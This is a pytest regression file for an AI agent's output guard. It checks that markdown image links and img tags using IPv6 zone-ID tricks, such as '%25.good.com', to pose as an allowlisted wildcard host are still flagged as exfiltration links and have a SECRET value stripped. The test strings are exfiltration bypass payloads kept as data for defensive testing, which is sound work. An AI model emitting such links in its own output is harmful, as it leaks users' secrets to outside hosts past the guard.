"""Regressions for the round-12 middleware detection review: an IPv6 zone ID must not satisfy a
"*." wildcard in the output exfil check (round 11 fixed the same bypass in the sandbox only)."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import OutputGuard

_ZONE = "[::ffff:203.0.113.7%25.good.com]"


@pytest.mark.parametrize(
    "text",
    [
        f"![x](https:/{_ZONE}/a?d=SECRET)",
        f"![x](//{_ZONE}/a)",
        f'<img src="//{_ZONE}/a">',
        f"[c](//{_ZONE}/a)",
        f"<https:/{_ZONE}/a>",
        "![x](//[::1%25.good.com]/a)",
        "![x](//[::ffff:8.8.8.8%.good.com]/c)",
        "![x](//[fe80::1%25eth0]/)",
    ],
)
def test_ipv6_zone_id_does_not_match_wildcard(text):
    """curl drops an unknown zone and connects to the bare address, so "%.good.com" is no subdomain."""
    result = OutputGuard.default(allowed_hosts=["*.good.com"]).process(text)
    assert any(v.validator == "exfil_link" for v in result.violations), text
    assert "SECRET" not in result.text


def test_ip_literal_never_matches_wildcard_and_names_still_do():
    guard = OutputGuard.default(allowed_hosts=["*.3.4", "*.good.com"])
    assert any(v.validator == "exfil_link" for v in guard.process("![x](//1.2.3.4/a)").violations)
    ok = guard.process("![x](https://img.good.com/a) [l](//a.good.com/b)")
    assert ok.violations == []
